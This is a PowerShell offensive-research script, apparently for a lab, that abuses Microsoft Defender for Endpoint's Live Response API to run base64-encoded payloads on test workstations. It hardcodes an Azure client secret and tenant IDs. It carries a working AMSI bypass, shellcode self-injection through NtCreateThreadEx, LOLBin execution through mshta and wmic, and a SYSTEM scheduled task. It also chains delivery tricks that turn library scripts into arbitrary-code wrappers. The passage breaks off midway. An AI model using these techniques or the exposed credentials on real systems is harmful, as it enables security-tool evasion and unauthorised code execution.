# ============================================================
# ITER18 -- Comprehensive Security Research
# Test A: 30 Execution Methods + 8 Delivery Variants
# Test B: Memory-Only Cross-Session Persistence (PID + WinExec shellcode, VirtualQueryEx scan)
# Test C: DLL Sideload TRUE Verify + IFEO + Service + Reboot
# Targets: ws1/ws2/ws3 (Win10, PPL=0x00)
# ============================================================
$ErrorActionPreference = 'Continue'

$tenantId  = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId     = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret    = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$baseUri   = 'https://api.securitycenter.microsoft.com'

$allMachines = @{
    ws1 = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'
    ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
    ws3 = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
}

Write-Host "=== ITER18 ==="
Write-Host "START: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

# ============================================================
# AUTH + HELPERS
# ============================================================
$tokenBody = @{ grant_type='client_credentials'; client_id=$appId; client_secret=$secret; scope='https://api.securitycenter.microsoft.com/.default' }
$tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody
$script:headers = @{ Authorization = "Bearer $($tok.access_token)"; 'Content-Type' = 'application/json' }
$script:tokenExpiry = (Get-Date).AddMinutes(55)
Write-Host "TOKEN: $(Get-Date -Format 'HH:mm:ss')"

function Ensure-Token {
    if ((Get-Date) -gt $script:tokenExpiry) {
        $tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody
        $script:headers = @{ Authorization = "Bearer $($tok.access_token)"; 'Content-Type' = 'application/json' }
        $script:tokenExpiry = (Get-Date).AddMinutes(55)
        Write-Host "TOKEN_REFRESH: $(Get-Date -Format 'HH:mm:ss')"
    }
}

function Run-B64 {
    param([string]$testName, [string]$machineId, [string]$machineName, [string]$code, [int]$timeout=300)
    Ensure-Token
    $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
    Write-Host "[$testName] B64=$([math]::Round($b64.Length/1024,1))KB"
    $body = @{
        Comment  = "i18_$testName"
        Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$b64}) })
    } | ConvertTo-Json -Depth 10
    Write-Host "[$testName] START on $machineName $(Get-Date -Format 'HH:mm:ss')"
    $actionId = $null
    for ($retry = 0; $retry -lt 5; $retry++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body
            $actionId = $resp.id; Write-Host "[$testName] ActionId=$actionId"; break
        } catch {
            Write-Host "[$testName] ERR: $_"
            try {
                $acts = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$machineId' and (status eq 'InProgress' or status eq 'Pending')" -Headers $script:headers
                foreach ($a in $acts.value) { Write-Host "[$testName] cancel $($a.id)"; Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null }
            } catch {}
            Start-Sleep 30
        }
    }
    if (-not $actionId) { return @{ Status='SUBMIT_FAIL'; Output='max retries' } }
    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10; Ensure-Token
        try {
            $st = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
            if ($st.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                Write-Host "[$testName] $($st.status) $(Get-Date -Format 'HH:mm:ss')"
                $output = ''
                try {
                    $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers
                    $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                    if ($raw -is [byte[]]) { $raw = [System.Text.Encoding]::UTF8.GetString($raw) }
                    if ($raw.Length -gt 20 -and $raw[0] -eq '{') {
                        $p = $raw | ConvertFrom-Json
                        $output = $p.script_output -replace '\\n', "`n" -replace '\\u0000', ''
                        if ($p.script_errors) { $output += "`nERRORS: $($p.script_errors)" }
                    } else { $output = $raw }
                } catch { $output = "FETCH_ERR: $_" }
                Write-Host $output
                return @{ Status=$st.status; Output=$output; ActionId=$actionId }
            }
        } catch {}
    }
    Write-Host "[$testName] TIMEOUT"; return @{ Status='TIMEOUT'; Output='' }
}

function Run-LR {
    param([string]$testName, [string]$machineId, [string]$machineName, [string]$body, [int]$timeout=300, [int]$resultIdx=0)
    Ensure-Token
    Write-Host "[$testName] START on $machineName $(Get-Date -Format 'HH:mm:ss')"
    $actionId = $null
    for ($retry = 0; $retry -lt 5; $retry++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body
            $actionId = $resp.id; Write-Host "[$testName] ActionId=$actionId"; break
        } catch {
            Write-Host "[$testName] ERR: $_"
            try {
                $acts = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$machineId' and (status eq 'InProgress' or status eq 'Pending')" -Headers $script:headers
                foreach ($a in $acts.value) { Write-Host "[$testName] cancel $($a.id)"; Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null }
            } catch {}
            Start-Sleep 30
        }
    }
    if (-not $actionId) { return @{ Status='SUBMIT_FAIL'; Output='max retries' } }
    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10; Ensure-Token
        try {
            $st = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
            if ($st.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                Write-Host "[$testName] $($st.status) $(Get-Date -Format 'HH:mm:ss')"
                $output = ''
                try {
                    $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=$resultIdx)" -Headers $script:headers
                    $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                    if ($raw -is [byte[]]) { $raw = [System.Text.Encoding]::UTF8.GetString($raw) }
                    if ($raw.Length -gt 20 -and $raw[0] -eq '{') {
                        $p = $raw | ConvertFrom-Json
                        $output = $p.script_output -replace '\\n', "`n" -replace '\\u0000', ''
                        if ($p.script_errors) { $output += "`nERRORS: $($p.script_errors)" }
                    } else { $output = $raw }
                } catch { $output = "FETCH_ERR: $_" }
                Write-Host $output
                return @{ Status=$st.status; Output=$output; ActionId=$actionId }
            }
        } catch {}
    }
    Write-Host "[$testName] TIMEOUT"; return @{ Status='TIMEOUT'; Output='' }
}

function Run-AH {
    param([string]$label, [string]$query)
    Ensure-Token
    try {
        $r = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body (@{Query=$query}|ConvertTo-Json)
        Write-Host "`n--- AH: $label ($($r.Results.Count) rows) ---"
        foreach ($row in $r.Results) { Write-Host "  $($row | ConvertTo-Json -Compress)" }
    } catch { Write-Host "AH_$label ERR: $_" }
}

$results = @{}

# ============================================================
# PHASE 0: MACHINE DISCOVERY
# ============================================================
Write-Host "`n--- CHECKING MACHINES (via AH) ---"

function Check-MachinesAH {
    Ensure-Token
    $q = "DeviceInfo | where DeviceName in ('ws1','ws2','ws3','ws1.ballpit.int','ws2.ballpit.int','ws3.ballpit.int') | summarize LastSeen=max(Timestamp) by DeviceName | extend MinAgo=datetime_diff('minute', now(), LastSeen) | order by MinAgo asc"
    try {
        $r = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body (@{Query=$q}|ConvertTo-Json)
        $found = @{}
        foreach ($row in $r.Results) {
            $dn = $row.DeviceName -replace '\.ballpit\.int$',''
            $ago = [int]$row.MinAgo
            if ($allMachines.ContainsKey($dn)) {
                Write-Host "  $dn : ${ago}min ago"
                if ($ago -lt 120) { $found[$dn] = $allMachines[$dn] }
            }
        }
        return $found
    } catch { Write-Host "  AH ERR: $_"; return @{} }
}

$onlineMachines = Check-MachinesAH
Write-Host "ONLINE: $($onlineMachines.Keys -join ', ') ($($onlineMachines.Count))"

if ($onlineMachines.Count -lt 1) {
    Write-Host "NO MACHINES - polling..."
    for ($poll = 1; $poll -le 10; $poll++) {
        Start-Sleep 120
        $onlineMachines = Check-MachinesAH
        Write-Host "  Poll $poll : $($onlineMachines.Count) online ($($onlineMachines.Keys -join ','))"
        if ($onlineMachines.Count -ge 1) { break }
    }
}

$wsPool = [string[]]@($onlineMachines.Keys | Sort-Object)
Write-Host "POOL: $($wsPool -join ',') count=$($wsPool.Count)"
if ($wsPool.Count -eq 0) { Write-Host "NO MACHINES ONLINE"; exit 1 }

# Cancel active sessions + probe each machine
$readyMachines = @()
foreach ($ws in $wsPool) {
    $mid = $onlineMachines[$ws]
    Ensure-Token
    # Cancel any stuck sessions
    try {
        $acts = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$mid' and (status eq 'InProgress' or status eq 'Pending')" -Headers $script:headers
        foreach ($a in $acts.value) { Write-Host "  Cancel $($a.id) ($($a.status)) on $ws"; Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null }
    } catch {}
}
Start-Sleep 30

# Probe each machine with a simple LR command
Write-Host "`n--- PRE-FLIGHT PROBE ---"
$failedFirst = @()
foreach ($ws in $wsPool) {
    $mid = $onlineMachines[$ws]
    Ensure-Token
    $probeBody = @{Comment="i18_probe_$ws";Commands=@(@{type='RunScript';params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "PROBE_OK"'))})})} | ConvertTo-Json -Depth 10
    try {
        $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$mid/runliveresponse" -Method POST -Headers $script:headers -Body $probeBody
        Write-Host "  $ws : ACCEPTED (ActionId=$($resp.id))"
        $readyMachines += $ws
        $pd = (Get-Date).AddSeconds(60)
        while((Get-Date) -lt $pd){ Start-Sleep 8; Ensure-Token; try{ $ps=Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($resp.id)" -Headers $script:headers; if($ps.status -notin @('InProgress','Pending')){Write-Host "  $ws : $($ps.status)";break} }catch{} }
    } catch {
        Write-Host "  $ws : FAILED -- will retry ($($_.Exception.Message -replace '.*\((\d+)\).*','$1'))"
        $failedFirst += $ws
    }
}
# Retry failed machines after another cancel cycle
if ($failedFirst.Count -gt 0 -and $readyMachines.Count -lt 2) {
    Write-Host "  Retrying $($failedFirst.Count) machine(s)..."
    foreach ($ws in $failedFirst) {
        $mid = $onlineMachines[$ws]; Ensure-Token
        try { $acts = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$mid' and (status eq 'InProgress' or status eq 'Pending')" -Headers $script:headers
              foreach ($a in $acts.value) { Write-Host "  Re-cancel $($a.id) on $ws"; Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null } }catch{}
    }
    Start-Sleep 30
    foreach ($ws in $failedFirst) {
        if ($ws -in $readyMachines) { continue }
        $mid = $onlineMachines[$ws]; Ensure-Token
        $probeBody = @{Comment="i18_probe2_$ws";Commands=@(@{type='RunScript';params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "PROBE_OK"'))})})} | ConvertTo-Json -Depth 10
        try {
            $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$mid/runliveresponse" -Method POST -Headers $script:headers -Body $probeBody
            Write-Host "  $ws : ACCEPTED on retry (ActionId=$($resp.id))"
            $readyMachines += $ws
            $pd = (Get-Date).AddSeconds(60)
            while((Get-Date) -lt $pd){ Start-Sleep 8; Ensure-Token; try{ $ps=Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($resp.id)" -Headers $script:headers; if($ps.status -notin @('InProgress','Pending')){Write-Host "  $ws : $($ps.status)";break} }catch{} }
        } catch { Write-Host "  $ws : STILL FAILED ($($_.Exception.Message -replace '.*\((\d+)\).*','$1'))" }
    }
}
Write-Host "READY: $($readyMachines -join ', ') ($($readyMachines.Count))"
if ($readyMachines.Count -eq 0) { Write-Host "NO MACHINES READY"; exit 1 }

# Assign: Test A = first, Test B = first (reuse after A), Test C = second (needs reboot)
$machA = $readyMachines[0]; $machAId = $onlineMachines[$machA]
if ($readyMachines.Count -ge 2) {
    $machB = $readyMachines[0]; $machBId = $onlineMachines[$machB]
    $machC = $readyMachines[1]; $machCId = $onlineMachines[$machC]
} else {
    $machB = $readyMachines[0]; $machBId = $onlineMachines[$machB]
    $machC = $readyMachines[0]; $machCId = $onlineMachines[$machC]
}
Write-Host "TEST A: $machA | TEST B: $machB | TEST C: $machC"

# Common AMSI bypass prefix
$amsi = @'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero);Write-Output "AMSI: patched"}}catch{Write-Output "AMSI_ERR: $_"}
'@

# ##############################################################
# TEST A: 30 EXECUTION METHODS + 8 DELIVERY VARIANTS [$machA]
# ##############################################################
Write-Host "`n######################################################"
Write-Host "# TEST A: MEGA EXECUTION [$machA]"
Write-Host "######################################################"

$a1_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== EXEC_STRESS_30 ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"

$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId
$pp=Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$ppid"
$gp=Get-CimInstance Win32_Process -Filter "ProcessId=$ppid" -EA SilentlyContinue
if($gp){$gpP=Get-Process -Id $gp.ParentProcessId -EA SilentlyContinue;Write-Output "GRANDPARENT: $($gpP.ProcessName) PID=$($gp.ParentProcessId)"}
$privEn=(whoami /priv 2>&1|Select-String 'Enabled'|Measure-Object).Count
Write-Output "PRIVS: $privEn"
Write-Output "BOOT: $((Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss'))"
Write-Output "LANG: $($ExecutionContext.SessionState.LanguageMode)"
Write-Output "POLICY: $(Get-ExecutionPolicy)"
try{$rt=(Get-MpPreference -EA Stop).DisableRealtimeMonitoring;Write-Output "RT_DISABLED: $rt"}catch{}
try{$tp=(Get-MpComputerStatus -EA Stop).IsTamperProtected;Write-Output "TAMPER: $tp"}catch{}

Write-Output "`n--- 30 EXEC METHODS ---"

# M01: Direct PS
Write-Output "M01_DIRECT: OK pid=$PID"

# M02: ScriptBlock::Create
$sb=[ScriptBlock]::Create('Write-Output "M02_SCRIPTBLOCK: OK"'); & $sb

# M03: IEX
Invoke-Expression 'Write-Output "M03_IEX: OK"'

# M04: cmd.exe /c
$m4=cmd.exe /c "echo M04_CMD: OK" 2>&1; Write-Output $m4

# M05: Nested powershell.exe
$m5=powershell.exe -NoP -C "Write-Output 'M05_NESTED: OK'" 2>&1; Write-Output $m5

# M06: .NET Process::Start
try{$psi6=[Diagnostics.ProcessStartInfo]@{FileName='cmd.exe';Arguments='/c echo M06_DOTNET: OK';RedirectStandardOutput=$true;UseShellExecute=$false;CreateNoWindow=$true};$p6=[Diagnostics.Process]::Start($psi6);Write-Output $p6.StandardOutput.ReadToEnd().Trim();$p6.WaitForExit()}catch{Write-Output "M06_ERR: $_"}

# M07: WMI Create
try{$m7r=([wmiclass]"Win32_Process").Create("cmd.exe /c echo M07");Write-Output "M07_WMI: pid=$($m7r.ProcessId) ret=$($m7r.ReturnValue)"}catch{Write-Output "M07_ERR: $_"}

# M08: Start-Process
try{$psi8=[Diagnostics.ProcessStartInfo]@{FileName='cmd.exe';Arguments='/c echo M08_START: OK';RedirectStandardOutput=$true;UseShellExecute=$false;CreateNoWindow=$true};$p8=[Diagnostics.Process]::Start($psi8);Write-Output $p8.StandardOutput.ReadToEnd().Trim();$p8.WaitForExit()}catch{Write-Output "M08_ERR: $_"}

# M09: EncodedCommand
$m9b=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "M09_ENCODED: OK"'))
$m9=powershell.exe -NoP -EncodedCommand $m9b 2>&1; Write-Output $m9

# M10: Add-Type Reflection
try{Add-Type -TypeDefinition 'public class M10T{public static string R(){return "M10_ADDTYPE: OK";}}' -Language CSharp;Write-Output ([M10T]::R())}catch{Write-Output "M10_ERR: $_"}

# M11: Dot-source inline
try{. {Write-Output "M11_DOTSOURCE: OK"}}catch{Write-Output "M11_ERR: $_"}

# M12: Invoke-Command
try{Invoke-Command -ScriptBlock {Write-Output "M12_INVOKE: OK"}}catch{Write-Output "M12_ERR: $_"}

# M13: WScript.Shell COM
try{$ws=New-Object -ComObject WScript.Shell;$e13=$ws.Exec("cmd.exe /c echo M13_COM: OK");Write-Output $e13.StdOut.ReadAll().Trim()}catch{Write-Output "M13_ERR: $_"}

# M14: PowerShell Runspace
try{$ps14=[PowerShell]::Create();$ps14.AddScript('"M14_RUNSPACE: OK"')|Out-Null;$r14=$ps14.Invoke();Write-Output "M14_RUNSPACE: $($r14[0])";$ps14.Dispose()}catch{Write-Output "M14_ERR: $_"}

# M15: CIM method
try{$m15r=Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='cmd.exe /c echo M15'} -EA Stop;Write-Output "M15_CIM: pid=$($m15r.ProcessId) ret=$($m15r.ReturnValue)"}catch{Write-Output "M15_ERR: $_"}

# M16: Start-Job
try{$j16=Start-Job -ScriptBlock {"M16_JOB: OK"};$r16=$j16|Wait-Job -Timeout 10|Receive-Job;Write-Output $r16;Remove-Job $j16 -Force -EA SilentlyContinue}catch{Write-Output "M16_ERR: $_"}

# M17: Second Add-Type
try{$m17t=Add-Type -TypeDefinition 'public class M17R{public static string R(){return "M17_ADDTYPE2: OK";}}' -PassThru;Write-Output ($m17t::R())}catch{Write-Output "M17_ERR: $_"}

# M18: Timer event
try{$t18=New-Object Timers.Timer -Property @{Interval=100;AutoReset=$false};Register-ObjectEvent $t18 Elapsed -Action {}|Out-Null;$t18.Start();Start-Sleep 1;Write-Output "M18_EVENT: triggered";Unregister-Event * -EA SilentlyContinue}catch{Write-Output "M18_ERR: $_"}

# M19: NtCreateThreadEx self-inject
try{
    $m19s=@"
using System;using System.Runtime.InteropServices;
public class N19{
[DllImport("kernel32.dll")]public static extern IntPtr VirtualAlloc(IntPtr a,uint s,uint t,uint p);
[DllImport("ntdll.dll")]public static extern int NtCreateThreadEx(out IntPtr t,int c,IntPtr o,IntPtr h,IntPtr s,IntPtr r,bool u,uint a0,uint b0,uint c0,IntPtr d);
[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint m);
[DllImport("kernel32.dll")]public static extern bool VirtualFree(IntPtr a,uint s,uint t);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")]public static extern IntPtr GetCurrentProcess();
}
"@
    Add-Type -TypeDefinition $m19s
    $a19=[N19]::VirtualAlloc([IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x40)
    $sc19=[byte[]]@(0x90)*60+@(0xC3)
    [Runtime.InteropServices.Marshal]::Copy($sc19,0,$a19,$sc19.Length)
    $th19=[IntPtr]::Zero
    $st19=[N19]::NtCreateThreadEx([ref]$th19,[int]0x1FFFFF,[IntPtr]::Zero,[N19]::GetCurrentProcess(),$a19,[IntPtr]::Zero,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
    [N19]::WaitForSingleObject($th19,[uint32]5000)|Out-Null
    [N19]::CloseHandle($th19)|Out-Null
    [N19]::VirtualFree($a19,[uint32]0,[uint32]0x8000)|Out-Null
    Write-Output "M19_NTCRT_SELF: OK status=$st19"
}catch{Write-Output "M19_ERR: $_"}

# M20: DynamicMethod IL Emit
try{$dm=New-Object Reflection.Emit.DynamicMethod('M20',[string],[type[]]@(),[object].Module);$il=$dm.GetILGenerator();$il.Emit([Reflection.Emit.OpCodes]::Ldstr,"M20_IL_EMIT: OK");$il.Emit([Reflection.Emit.OpCodes]::Ret);$del=$dm.CreateDelegate([Func[string]]);Write-Output ($del.Invoke())}catch{Write-Output "M20_ERR: $_"}

# M21: RunspacePool
try{$pool=[Management.Automation.Runspaces.RunspaceFactory]::CreateRunspacePool(1,1);$pool.Open();$ps21=[PowerShell]::Create();$ps21.RunspacePool=$pool;$ps21.AddScript('"M21_POOL: OK"')|Out-Null;$r21=$ps21.Invoke();Write-Output "M21_POOL: $($r21[0])";$ps21.Dispose();$pool.Close()}catch{Write-Output "M21_ERR: $_"}

# M22: wmic.exe LOLBin
try{$m22=wmic.exe process call create "cmd.exe /c echo M22" 2>&1|Out-String;$pid22=if($m22-match'ProcessId\s*=\s*(\d+)'){$Matches[1]}else{"?"};Write-Output "M22_WMIC: pid=$pid22"}catch{Write-Output "M22_ERR: $_"}

# M23: mshta.exe LOLBin
try{$p23=[Diagnostics.Process]::Start("mshta.exe",'vbscript:Execute("Close")');$p23.WaitForExit(5000)|Out-Null;Write-Output "M23_MSHTA: exit=$($p23.ExitCode) pid=$($p23.Id)"}catch{Write-Output "M23_ERR: $_"}

# M24: Env var IEX
try{$env:M24='Write-Output "M24_ENV_IEX: OK"';Invoke-Expression $env:M24;Remove-Item env:M24 -EA SilentlyContinue}catch{Write-Output "M24_ERR: $_"}

# M25: CSharpCodeProvider in-memory
try{$pv=[Microsoft.CSharp.CSharpCodeProvider]::new();$cp=[CodeDom.Compiler.CompilerParameters]::new();$cp.GenerateInMemory=$true;$cr=$pv.CompileAssemblyFromSource($cp,'public class M25A{public static string R(){return "M25_CSHARP: OK";}}');Write-Output ($cr.CompiledAssembly.GetType("M25A").GetMethod("R").Invoke($null,@()))}catch{Write-Output "M25_ERR: $_"}

# M26: PS5 Class method
try{Invoke-Expression 'class M26C{static [string] Run(){return "M26_CLASS: OK"}}';Write-Output ([M26C]::Run())}catch{Write-Output "M26_ERR: $_"}

# M27: Assembly.Load from byte array
try{$pv27=[Microsoft.CSharp.CSharpCodeProvider]::new();$cp27=[CodeDom.Compiler.CompilerParameters]::new();$cp27.GenerateInMemory=$false;$cp27.OutputAssembly="$env:TEMP\m27_$([guid]::NewGuid().ToString('N').Substring(0,8)).dll";$cr27=$pv27.CompileAssemblyFromSource($cp27,'public class M27A{public static string R(){return "M27_ASMLOAD: OK";}}');$bytes27=[IO.File]::ReadAllBytes($cp27.OutputAssembly);Remove-Item $cp27.OutputAssembly -Force -EA SilentlyContinue;$asm27=[Reflection.Assembly]::Load($bytes27);Write-Output ($asm27.GetType("M27A").GetMethod("R").Invoke($null,@()))}catch{Write-Output "M27_ERR: $_"}

# M28: Register-EngineEvent callback
try{Register-EngineEvent -SourceIdentifier M28Ev -Action {$global:m28r="M28_ENGINE_EVENT: OK"}|Out-Null;[void](New-Event -SourceIdentifier M28Ev);Start-Sleep 1;Write-Output $global:m28r;Unregister-Event M28Ev -EA SilentlyContinue}catch{Write-Output "M28_ERR: $_"}

# M29: Scheduled Task create+execute
try{$m29a='Write-Output M29_TASK_OK > C:\Windows\Temp\m29.txt';$m29e=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($m29a));schtasks.exe /create /tn "i18m29" /tr "powershell.exe -NoP -Enc $m29e" /sc once /st 00:00 /ru SYSTEM /f 2>&1|Out-Null;schtasks.exe /run /tn "i18m29" 2>&1|Out-Null;Start-Sleep 3;$m29f=Get-Content C:\Windows\Temp\m29.txt -EA SilentlyContinue;Write-Output "M29_SCHTASK: $(if($m29f){'OK'}else{'NOFILE'})";schtasks.exe /delete /tn "i18m29" /f 2>&1|Out-Null;Remove-Item C:\Windows\Temp\m29.txt -Force -EA SilentlyContinue}catch{Write-Output "M29_ERR: $_"}

# M30: Shell.Application COM
try{$sa=New-Object -ComObject Shell.Application;$sDir=$sa.NameSpace(0x25).Self.Path;Write-Output "M30_SHELL_APP: OK dir=$sDir"}catch{Write-Output "M30_ERR: $_"}

# Post-context verify
Write-Output "`n--- POST_CONTEXT ---"
Write-Output "PID: $PID USER: $(whoami) LANG: $($ExecutionContext.SessionState.LanguageMode)"
$postPriv=(whoami /priv 2>&1|Select-String 'Enabled'|Measure-Object).Count
Write-Output "PRIVS: $postPriv CHANGED: $($postPriv-ne$privEn)"
Write-Output "*** EXEC_STRESS_COMPLETE ***"
'@
$results['A1_MEGA'] = Run-B64 -testName 'A1_MEGA' -machineId $machAId -machineName $machA -code $a1_code -timeout 300

# ---- DELIVERY VARIANTS ----
Write-Host "`n--- DELIVERY VARIANTS ---"

# D02: Args-only (forbidden chars via st3_argsforbidden.ps1)
$d2_args = 'CHARS: $"<>\|,.:;' + "'" + '` pid=$PID host=$(hostname)'
$d2_body = @{
    Comment = "i18_D02_ARGS"
    Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value='st3_argsforbidden.ps1'},@{key='Args';value=$d2_args}) })
} | ConvertTo-Json -Depth 10
$results['D02_ARGS'] = Run-LR -testName 'D02_ARGS' -machineId $machAId -machineName $machA -body $d2_body

# D03: Multi-command 2x API
$d3_c1 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "D03_CMD1: OK host=$(hostname) pid=$PID"'))
$d3_c2 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "D03_CMD2: OK host=$(hostname) pid=$PID"'))
$d3_body = @{
    Comment = "i18_D03_MULTI"
    Commands = @(
        @{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$d3_c1}) },
        @{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$d3_c2}) }
    )
} | ConvertTo-Json -Depth 10
$results['D03_MULTI'] = Run-LR -testName 'D03_MULTI' -machineId $machAId -machineName $machA -body $d3_body
if ($results['D03_MULTI'].ActionId) {
    try {
        Ensure-Token
        $dl2 = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($results['D03_MULTI'].ActionId)/GetLiveResponseResultDownloadLink(index=1)" -Headers $script:headers
        $raw2 = (Invoke-WebRequest -Uri $dl2.value -UseBasicParsing).Content
        if ($raw2 -is [byte[]]) { $raw2 = [System.Text.Encoding]::UTF8.GetString($raw2) }
        if ($raw2.Length -gt 20 -and $raw2[0] -eq '{') { $p2=$raw2|ConvertFrom-Json; $out2=$p2.script_output -replace '\\n',"`n" } else { $out2=$raw2 }
        Write-Host "D03_CMD2: $out2"
    } catch { Write-Host "D03_CMD2_ERR: $_" }
}

# D04: PutFile + RunScript chain (upload data file then run script to verify)
$d4_b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "D04_PUTFILE_CHAIN: OK"; $dl="C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"; $f=Get-ChildItem $dl -EA SilentlyContinue|Select-Object -First 3; Write-Output "DL_FILES: $($f.Name -join ",")"'))
$d4_body = @{
    Comment = "i18_D04_PUTFILE"
    Commands = @(
        @{ type='PutFile'; params=@(@{key='FileName';value='st3_b64exec.ps1'}) },
        @{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$d4_b64}) }
    )
} | ConvertTo-Json -Depth 10
$results['D04_PUTFILE'] = Run-LR -testName 'D04_PUTFILE' -machineId $machAId -machineName $machA -body $d4_body -resultIdx 1

# D05: Cross-script (random library .ps1)
Ensure-Token
try {
    $libFiles = Invoke-RestMethod -Uri "$baseUri/api/libraryfiles" -Headers $script:headers
    $crossScript = ($libFiles.value | Where-Object { $_.fileName -like '*.ps1' -and $_.fileName -ne 'st3_b64exec.ps1' -and $_.fileName -ne 'st3_argsforbidden.ps1' } | Get-Random)
    if ($crossScript) {
        Write-Host "D05: Using $($crossScript.fileName)"
        $d5_body = @{
            Comment = "i18_D05_CROSS"
            Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value=$crossScript.fileName},@{key='Args';value='D05_CROSS: OK'}) })
        } | ConvertTo-Json -Depth 10
        $results['D05_CROSS'] = Run-LR -testName 'D05_CROSS' -machineId $machAId -machineName $machA -body $d5_body
    } else { Write-Host "D05: no eligible .ps1 in library" }
} catch { Write-Host "D05_ERR: $_" }

# D06: .py extension (proves SenseIR wraps .py → .ps1)
$d6_body = @{
    Comment = "i18_D06_PY"
    Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value='test14.py'}) })
} | ConvertTo-Json -Depth 10
$results['D06_PY'] = Run-LR -testName 'D06_PY' -machineId $machAId -machineName $machA -body $d6_body

# D07: .txt extension (proves SenseIR wraps .txt → .ps1)
$d7_body = @{
    Comment = "i18_D07_TXT"
    Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value='test14.txt'}) })
} | ConvertTo-Json -Depth 10
$results['D07_TXT'] = Run-LR -testName 'D07_TXT' -machineId $machAId -machineName $machA -body $d7_body

# D08: Cross-script B64 via random library script (proves ANY script is a B64 wrapper)
